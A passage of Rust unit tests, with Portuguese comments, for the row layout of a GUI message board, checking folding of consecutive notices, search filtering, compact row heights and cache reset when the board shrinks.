    ctx.run_ui(input(0.0, vec![]), |ui| {
        let mut rows = BoardRows::default();
        assert!(rows.update(
            ui.painter(),
            &entries,
            &empty_n,
            key(false, Vec::new(), ""),
            &p
        ));
        let folds: Vec<(u64, u32, u64)> = rows
            .rows
            .iter()
            .map(|r| (entries[r.idx as usize].n, r.fold, r.end))
            .collect();
        assert_eq!(
            folds,
            [(1, 0, 1), (2, 3, 4), (5, 0, 5), (6, 0, 6)],
            "três avisos numa linha; o sozinho fica"
        );
        assert_eq!(rows.rows[1].h, FOLD_H + COMFY.gap);
        assert!(
            (rows.total - rows.rows.iter().map(|r| r.h).sum::<f32>()).abs() < 0.01,
            "a soma acompanha a linha que encolheu"
        );
        // Pular para o aviso #3 cai na linha que o recolhe.
        assert_eq!(rows.rows.partition_point(|r| r.end < 3), 1);
        // Chegando aos poucos, dá o mesmo.
        let mut slow = BoardRows::default();
        for k in 1..=entries.len() {
            assert!(slow.update(
                ui.painter(),
                &entries[..k],
                &empty_n,
                key(false, Vec::new(), ""),
                &p
            ));
        }
        assert_eq!(
            slow.rows
                .iter()
                .map(|r| (r.fold, r.end))
                .collect::<Vec<_>>(),
            rows.rows
                .iter()
                .map(|r| (r.fold, r.end))
                .collect::<Vec<_>>()
        );
        // Aberta, ou buscando, cada aviso tem a sua linha.
        assert!(rows.update(
            ui.painter(),
            &entries,
            &empty_n,
            key(false, vec![2], ""),
            &p
        ));
        assert_eq!(rows.rows.len(), 6);
        assert!(rows.update(
            ui.painter(),
            &entries,
            &empty_n,
            key(false, Vec::new(), "aviso"),
            &p
        ));
        assert_eq!(rows.rows.len(), 3);
        // Compacto: as mesmas linhas, mais baixas.
        let mut comfy = BoardRows::default();
        let mut compact = BoardRows::default();
        assert!(
            comfy.update(
                ui.painter(),
                &entries,
                &empty_n,
                key(false, vec![2], ""),
                &p
            ) && compact.update(ui.painter(), &entries, &empty_n, key(true, vec![2], ""), &p)
        );
        assert_eq!(comfy.rows.len(), compact.rows.len());
        assert!(
            compact.total < comfy.total,
            "{} < {}",
            compact.total,
            comfy.total
        );
    })
    .textures_delta
    .clear();
}

#[test]
fn the_row_cache_starts_over_when_the_board_shrinks() {
    let (app, id, root) = demo("shrink", "board");
    let ctx = headless();
    let p = theme::LIGHT;
    let entries = app.swarm.engines[&id].entries.clone();
    let key = || RowsKey {
        swarm: id.clone(),
        query: String::new(),
        agent: None,
        pair: None,
        channel: None,
        width: 600,
        news: 0,
        compact: false,
        open_notes: Vec::new(),
    };
    let mut rows = BoardRows::default();
    let empty_n: HashSet<String> = HashSet::new();
    ctx.run_ui(input(0.0, vec![]), |ui| {
        assert!(rows.update(ui.painter(), &entries, &empty_n, key(), &p));
        let all = rows.rows.len();
        assert!(all > 4 && rows.done == entries.len());
        // O arquivo do quadro foi trocado por um menor: nada do que foi medido antes vale.
        let half = &entries[..entries.len() / 2];
        assert!(rows.update(ui.painter(), half, &empty_n, key(), &p));
        assert_eq!(rows.done, half.len());
        assert_eq!(
            rows.rows.len(),
            half.iter().filter(|x| view::shown(x)).count()
        );
        assert!(rows.rows.len() < all && rows.rows.iter().all(|r| (r.idx as usize) < half.len()));
    })
    .textures_delta
    .clear();
    close(app, root);
}
